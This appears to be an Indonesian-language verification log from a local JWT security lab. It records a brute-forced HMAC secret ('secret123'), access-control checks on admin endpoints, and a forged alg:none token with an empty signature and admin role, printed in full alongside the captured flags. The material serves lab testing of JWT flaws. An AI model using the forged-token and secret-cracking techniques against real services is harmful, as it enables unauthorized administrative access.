# Verifikasi — keluaran asli

Lab: `jwtlab` (`node:20-alpine`, jsonwebtoken 9.0.3), `127.0.0.1:8884`, tanggal 2026-12-19T22:04:50Z.
Log mentah: `~/.hermes/labs/jwt-lab/bukti.log`.

```
$ brute.py -> COCOK setelah 2 percobaan: 'secret123'
$ token user -> /admin/flag -> {"error":"bukan admin","role":"user"} [403]
$ token user -> /admin/panel -> {"msg":"panel admin","user":"budi","role":"user","flag":"FLAG{panel_terbuka}"} [200]
$ alg:none -> /admin/panel -> {"msg":"panel admin","user":"penyusup","role":"admin","flag":"FLAG{panel_terbuka}"} [200]
$ alg:none -> /admin/flag -> {"error":"unauthorized"} [401]
$ alg:None -> /admin/panel -> {"error":"unauthorized"} [401]
$ HS256 secret123 -> /admin/flag -> {"msg":"rahasia admin","flag":"FLAG{jwt_lab_admin_ok}"} [200]
$ kunci salah -> /admin/flag -> {"error":"unauthorized"} [401]
```

Varian `alg:"None"` (kapital) ditolak di endpoint longgar (`401`) — perbandingan `alg` literal case-sensitive.

Bentuk token `none` yang dipakai (3 bagian, tanda tangan kosong):
`eyJhbGciOiJub25lIiwidHlwIjoiSldUIn0.eyJzdWIiOiJwZW55dXN1cCIsInJvbGUiOiJhZG1pbiJ9.`

Dekode header/klaim: `{"alg":"none","typ":"JWT"}` / {"sub":"penyusup","role":"admin"}.

Cara ulang: ikuti `references/lab-jwtlab.md` lalu langkah 1–8 di SKILL.md.
